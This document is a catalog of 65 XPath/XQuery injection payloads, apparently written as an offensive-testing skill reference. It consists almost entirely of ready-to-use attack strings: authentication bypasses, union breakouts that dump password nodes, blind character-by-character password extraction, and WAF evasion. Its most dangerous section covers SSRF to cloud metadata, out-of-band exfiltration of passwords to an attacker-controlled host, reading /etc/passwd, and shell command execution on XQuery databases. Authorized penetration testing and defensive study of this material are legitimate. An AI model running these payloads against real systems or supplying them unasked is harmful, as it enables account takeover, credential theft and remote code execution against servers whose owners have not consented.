# XPath / XQuery Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§H. Foundation is PortSwigger / OWASP WSTG /
PayloadsAllTheThings / HackTricks; advanced entries draw on xcat internals, XQuery
engine docs, and real writeups. Payloads are shown for a **single-quoted string
context** (`//user[name='‹HERE›']`) unless noted — swap quotes for Context B, drop
quotes for numeric Context C (`02`). Keep extraction to a proof in client work. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 8 · §B 8 · §C 7 · §D 8 · §E 8 · §F 8 · §G 10 · §H 8 = **65**
> distinct techniques. Pick by context (`02`) and engine (`01` §3). §G needs
> XPath 2.0+/XQuery — fingerprint first.

---

## §A — Detection & confirmation primitives

**▸ A1. Single-quote fault probe ★.** Append `'`; a 500 / XPath parse error / changed
result a benign value doesn't cause = you reached a string literal.
```
'          then ''  (two quotes should "repair" it if it's really a string context)
```

**▸ A2. Double-quote / mixed-quote probe.** When `'` is escaped or the literal is
double-quoted.
```
"          `          \'
```

**▸ A3. Boolean parity (string) ★.** Logically TRUE vs FALSE should give two
distinguishable responses (set size, login result, status).
```
' or '1'='1          vs          ' or '1'='2
' and '1'='1          vs          ' and '1'='2
```

**▸ A4. Numeric parity (unquoted context) ★.** Prove unquoted/numeric injection with no
metacharacters.
```
1 or 1=1             vs          1 or 1=2
id=2-1  (→ page for 1)           id=(2)
```

**▸ A5. Predicate-close probe.** Confirm you can close the `[...]` predicate.
```
']          ')]          ']|a['
```

**▸ A6. Function-call probe.** Confirm you sit inside a function argument.
```
')          ','x')          ',1)
```

**▸ A7. Error-string fingerprint.** Trigger an engine-specific error to ID the library
(`01` §3) — the message names `lxml`, `System.Xml.XPath`, `javax.xml.xpath`, `Saxon`,
`XQST`/`XPST` (XQuery static error), etc.
```
'           count(          substring(          ]]][[[
```

**▸ A8. OOB / timing confirmation (2.0+) ★.** For silent injections: force a callout or a
delay only when injected (`§G`).
```
' and doc-available('http://‹YOUR-HOST›/') or '1'='1       (OOB confirm)
' and (if('1'='1') then doc('http://10.255.255.1/') else 1) and '1'='1   (timing confirm)
```

---

## §B — Authentication bypass & result-set widening

The payloads that turn a filter into "select everything" or flip a login. Full
operator-precedence treatment in `06`.

**▸ B1. Classic always-true ★.** Close the quote, OR a tautology, re-balance.
```
' or '1'='1
```

**▸ B2. Empty-string tautology ★.** Shortest universal widener.
```
' or ''='
```

**▸ B3. Symmetric OR (both sides).** Neutralizes a trailing `and password=...` clause by
dominating with OR on both ends.
```
x' or 1=1 or 'x'='y
' or '1'='1' or 'a'='a
```

**▸ B4. Double-quoted tautology.** Context B.
```
" or "1"="1          " or ""="
```

**▸ B5. Numeric tautology.** Context C (no quotes).
```
or 1=1              0 or 1=1
```

**▸ B6. Target a specific account.** Log in as a chosen user without their password by
making only the username clause matter.
```
admin' or '1'='1' or 'a'='a
admin' and '1'='1               (if password clause is separately satisfiable/absent)
```

**▸ B7. `not()` / inequality widener.** When `=`-tautologies are filtered.
```
' or not(1=2) or 'a'='a
' or '1'!='2
```

**▸ B8. Count-based widener.** Returns the set when at least one node exists — also a
structure probe.
```
' or count(//user)>0 or 'a'='a
' or 1=1 or count(/)=0 or 'a'='a
```

---

## §C — Predicate / union breakout & in-band read

When a node set renders, break out of the current predicate and **union** other nodes
into the result so you read them directly from the page.

**▸ C1. Node-set union breakout ★★.** The signature XPath payload — close the predicate,
`|` every element into the result, re-open a dummy predicate to stay valid.
```
']|//*|a['
```
Returns every element in the document. Narrow with `//user/*`, `//password`, etc.

**▸ C2. Targeted union.** Union just the secret node set into the visible one.
```
']|//user/password/text()|a['
']|//password|a['
```

**▸ C3. Predicate-append (not inside a predicate).** If your input is a standalone step,
append your own predicate and union.
```
‹input›]|//*|a[1    →    original]|//*|a[1]
```

**▸ C4. Parent/ancestor pivot ★.** From a matched node, read its siblings/parent (e.g.
match on username, read the adjacent password).
```
') and contains(../password,'
') and starts-with(../password,'c
```

**▸ C5. Function-arg + predicate breakout.** Context E — close the function and predicate,
union, re-open.
```
')] | //user/*[contains(*,'
```

**▸ C6. `|` to merge the whole document into a single-node sink.** When the sink shows
only the first node, union so your target becomes first (combine with `position()`/
`[last()]`).
```
']|//user[1]/password/text()|a['
```

**▸ C7. Attribute harvest.** Pull every attribute value (ids, roles, tokens stored as
attrs).
```
']|//@*|a['
']|//user/@*|a['
```

---

## §D — Node & structure discovery (map the document)

There is no `information_schema` — you enumerate the tree with node functions. Use these
in-band (union the result) or as boolean oracles (`§E`).

**▸ D1. Root element name ★.** Learn the top-level tag.
```
' or name(/*)='‹guess›' or 'a'='a                 (boolean)
']|name(/*)|a['                                    (in-band, reads it out)
```

**▸ D2. Child count at a path ★.** Fan-out of the tree.
```
' and count(/*)=1 and '1'='1
' and count(/*/*)=‹N› and '1'='1
' and count(//user)=‹N› and '1'='1
```

**▸ D3. `name()` / `local-name()` of the Nth child.** Walk element names positionally.
`local-name()` strips the namespace prefix.
```
' and name(/*[1]/*[‹n›])='password' and '1'='1
' and local-name(//user[1]/*[‹n›])='‹guess›' and '1'='1
```

**▸ D4. Attribute enumeration.** Count and name attributes on a node.
```
' and count(//user[1]/@*)=‹N› and '1'='1
' and name(//user[1]/@*[‹n›])='role' and '1'='1
```

**▸ D5. `namespace-uri()` probe.** Discover namespaces (matters for 2.0+ and for
crafting matching node tests).
```
' and namespace-uri(/*)='‹guess›' or '1'='1
```

**▸ D6. Text-node / comment / PI discovery.** Confirm where data lives.
```
' and count(//user[1]/text())>0 and '1'='1
' and count(//comment())=‹N› and '1'='1
```

**▸ D7. `position()` / `last()` row addressing ★.** Count nodes and address a specific
one for extraction.
```
' and count(//user)=last() and '1'='1
']|//user[position()=‹n›]/name|a['
```

**▸ D8. `string-length()` of a target value ★.** The length you need before char-walking
(`§E`/`§F`).
```
' and string-length(//user[1]/password)=‹LEN› and '1'='1
' and string-length(//user[1]/password)>‹N› and '1'='1     (binary search the length)
```

---

## §E — Boolean-blind extraction (the inferential core)

No data reflects, but true/false behaviour differs. Build an oracle, then extract. Full
driver loop + binary search in `04`. Each `‹cond›` plugs into
`' and ‹cond› and '1'='1`.

**▸ E1. Boolean oracle baseline ★.** Establish the TRUE vs FALSE signature.
```
' and '1'='1            (TRUE)          ' and '1'='2            (FALSE)
```

**▸ E2. Existence oracle.** Confirm a node/path before char-walking.
```
' and count(//user)>0 and '1'='1
' and boolean(//user[name='admin']) and '1'='1
```

**▸ E3. Char equality walk ★.** Guess each char with `=` + `substring`.
```
' and substring(//user[1]/password,‹n›,1)='‹c›' and '1'='1
```

**▸ E4. `starts-with()` prefix walk ★.** Grow a known prefix one char at a time (robust
when `substring` indexing is awkward).
```
' and starts-with(//user[1]/password,'‹known›‹c›') and '1'='1
```

**▸ E5. `contains()` membership.** Test whether a char/substring appears (coarse, good
for alphabet reduction).
```
' and contains(//user[1]/password,'‹c›') and '1'='1
```

**▸ E6. `substring-before` index walk ★ (XPath-1.0 binary search).** The trick that gives
you ordering without `<`/`>` on strings: map each char to its index in a known alphabet,
then binary-search the index.
```
' and string-length(substring-before('‹ALPHABET›',substring(//user[1]/password,‹n›,1)))>‹mid› and '1'='1
```
⚑ `‹ALPHABET›` = your ordered charset (e.g. `abcdefghijklmnopqrstuvwxyz0123456789`).
A char not in it ⇒ `substring-before`='' ⇒ length 0 — include every expected char.

**▸ E7. `translate()` class test.** Cheaply classify a char (digit? letter?) to shrink
the search space before equality-walking.
```
' and translate(substring(//user[1]/password,‹n›,1),'0123456789','')='' and '1'='1
   (TRUE ⇒ the char is a digit — translate removed it to empty)
```

**▸ E8. Conditional-error boolean oracle.** No visible boolean diff, but errors toggle —
turn an error into the bit (great when the only signal is 200 vs 500).
```
' and substring(//user[1]/password,‹n›,1)='‹c›' and string-length(name(/*[0 div 0]))>0 and '1'='1
```
⚑ Pick an expression that errors only on the TRUE branch; `0 div 0`/bad index are
portable error triggers.

---

## §F — String / character extraction primitives

The building blocks `§E` and `04` compose. Shown as boolean conditions; union them
(`§C`) for in-band read.

**▸ F1. `substring(s,start,len)` ★.** Pull one char (1-indexed).
```
substring(//user[1]/password,‹n›,1)
```

**▸ F2. `string-length(s)` ★.** Length for the extraction loop bound (`§D8`).
```
string-length(//user[1]/password)
```

**▸ F3. `substring-before` / `substring-after`.** Slice around a delimiter — useful for
`user:pass`-style text and for the index-walk (`§E6`).
```
substring-before(//token,'.')          substring-after(//token,':')
```

**▸ F4. `concat()` single-request squeeze ★.** Fold several fields into one string so one
extraction loop dumps a whole record.
```
']|concat(//user[1]/name,':',//user[1]/password)|a['
' and starts-with(concat(//user[1]/name,':',//user[1]/password),'‹known›') and '1'='1
```

**▸ F5. `normalize-space()`.** Strip surrounding/collapse internal whitespace so offsets
line up (XML pretty-printing adds whitespace text nodes).
```
substring(normalize-space(//user[1]/password),‹n›,1)
```

**▸ F6. `string-to-codepoints()` (2.0+) ★.** Numeric code point per char → clean binary
search with `>`/`<` on integers (no alphabet trick needed).
```
' and string-to-codepoints(//user[1]/password)[‹n›]>‹mid› and '1'='1
```

**▸ F7. `lower-case()`/`upper-case()` fold (2.0+).** Halve the alphabet (case-insensitive
pass first, then recover case).
```
' and substring(lower-case(//user[1]/password),‹n›,1)='‹c›' and '1'='1
```

**▸ F8. `matches()` regex oracle (2.0+) ★.** One request classifies a char against a
character class — fastest search-space reduction available.
```
' and matches(substring(//user[1]/password,‹n›,1),'[0-9]') and '1'='1
' and matches(//user[1]/password,'^admin') and '1'='1
```

---

## §G — XPath 2.0/3.0 & XQuery advanced (SSRF · file read · OOB · timing · RCE · error)

Needs a 2.0+/XQuery engine (`01` §3, fingerprint first). Full treatment in `05`.

**▸ G1. `doc()` SSRF ★★.** Make the server fetch an arbitrary URL — internal services,
cloud metadata, port probing.
```
' and doc('http://169.254.169.254/latest/meta-data/') or '1'='1
']|doc('http://‹internal›/')//*|a['
```

**▸ G2. `doc()` OOB exfiltration ★★.** Carry stolen data out in the URL to your host.
```
']|doc(concat('http://‹YOUR-HOST›/x?p=',//user[1]/password))|a['
' and doc(concat('http://‹YOUR-HOST›/',encode-for-uri(//user[1]/password))) or '1'='1
```

**▸ G3. `doc-available()` boolean/OOB oracle ★.** Boolean-safe callout (returns
true/false, doesn't need the response to be XML) — ideal blind confirm + exfil.
```
' and doc-available(concat('http://‹YOUR-HOST›/',substring(//user[1]/password,‹n›,1))) and '1'='1
```

**▸ G4. `unparsed-text()` arbitrary file read ★★.** Reads *any* text file (not just
well-formed XML) — `/etc/passwd`, source, config, keys.
```
']|unparsed-text('file:///etc/passwd')|a['
' and contains(unparsed-text('/etc/passwd'),'root') or '1'='1
']|unparsed-text('http://‹internal›/secret')|a['
```

**▸ G5. `doc()` XML file read.** Reads well-formed XML files into the result (web.config,
WEB-INF, XML app data).
```
']|doc('file:///var/www/app/config.xml')//*|a['
```

**▸ G6. `collection()` directory/corpus read.** Enumerate/read a collection of documents
(engine-dependent) — broader file/DB reach than single `doc()`.
```
']|collection('file:///var/www/?select=*.xml')//*|a['
```

**▸ G7. Timing via dead/slow `doc()` ★.** No `sleep()` in XPath — gate a fetch to a
non-routable host so only the TRUE branch hangs.
```
' and (if(substring(//user[1]/password,‹n›,1)='‹c›') then doc('http://10.255.255.1/') else 1) and '1'='1
```

**▸ G8. Timing via heavy computation.** When outbound is blocked — force an expensive
conditional expression (large sequence / cartesian count).
```
' and (if(‹cond›) then count((1 to 5000000)[. mod 2=0]) else 1) and '1'='1
' and (if(‹cond›) then string-length(string-join((for $i in 1 to 4000000 return 'x'),'')) else 1) and '1'='1
```

**▸ G9. Error-based leakage.** Coerce the evaluated value into an engine error message
that the app echoes (PHP warnings, verbose Java/Saxon traces).
```
' and (1 div string-length(substring(//user[1]/password,1,0)))=1 or '1'='1   (div-by-zero w/ data in trace on some engines)
```

**▸ G10. XQuery FLWOR / extension-function RCE ★★.** On native XML DBs, break into XQuery
and call the engine's shell/eval module (see `05` for exact syntax per engine).
```
'; import module namespace proc='http://basex.org/modules/proc'; proc:system('id') (: BaseX :)
', util:eval('system:get-version()')                                              (: eXist-db :)
```
⚑ These are state-changing/RCE — demonstrate with a read-only command (`id`, version)
on authorized targets only.

---

## §H — WAF / filter bypass (catalog; full detail in `05`/`07`)

**▸ H1. Quote-free injection ★.** When quotes are stripped, stay in a numeric/boolean
context or reference nodes without literals.
```
or 1=1                or count(//*)>0              or name(/*)=name(/*)
```

**▸ H2. Build strings without quotes (2.0+) ★.** `codepoints-to-string()` or `translate`
to manufacture the literal a filter blocks.
```
codepoints-to-string((97,100,109,105,110))         (→ 'admin')
translate(.,'','')                                  (manipulate without a literal)
```

**▸ H3. `concat()` to reassemble a blocked keyword/string.** Split a filtered token.
```
concat('ad','min')          concat('java','script:')   (for href sinks via XPath-built URLs)
```

**▸ H4. Operator word-swap.** If `and`/`or` are filtered, use set/boolean equivalents.
```
' or '1'='1    →    '][//user]['   (predicate stacking)
not(1=2)                           (instead of 1=1)
|  (union)      instead of a boolean OR to merge sets
```

**▸ H5. Whitespace & encoding variants.** Tabs/newlines separate tokens; URL/double-URL
encode for the WAF, let the app decode.
```
'%09or%09'1'='1            '%0aor%0a'1'='1            %2527 (double-encoded quote)
```

**▸ H6. XQuery/XPath-2.0 comments to split tokens ★.** `(: :)` can sit *inside* an
expression on a 2.0+ engine to break a keyword the WAF matches.
```
' or(:x:)'1'='1           ' o(:c:)r '1'='1
```

**▸ H7. Case & function-arg obfuscation.** ⚑ Function *names* are case-sensitive — don't
randomize them. But node tests via `name()`/`local-name()` dodge literal node-name
filters, and nesting functions hides intent.
```
//*[local-name()='user']          substring(normalize-space(x),1,1)
```

**▸ H8. Logic restructuring to avoid signatured payloads.** Replace the flagged
`' or '1'='1` with an equivalent WAFs don't template.
```
' or 2>1 or 'a'='a        ' or string-length('x')=1 or 'a'='a        ']|//*[true()]|a['
```

---

## Choosing fast

- Confirmed injection? → classify context (`02`), then §B/§C breakout.
- Node set renders → §C (union + read), one request.
- Only behaviour differs → §E/§F (boolean char-walk), see `04`.
- Totally silent → §G (OOB `doc()` on 2.0+, or timing).
- Need the engine's extra powers → fingerprint (`01` §3), then §G and `05`.
- A quote/keyword is filtered → §H and `05`/`07`.
- Want it automated → `xcat`/`xxxpwn` (`08`).
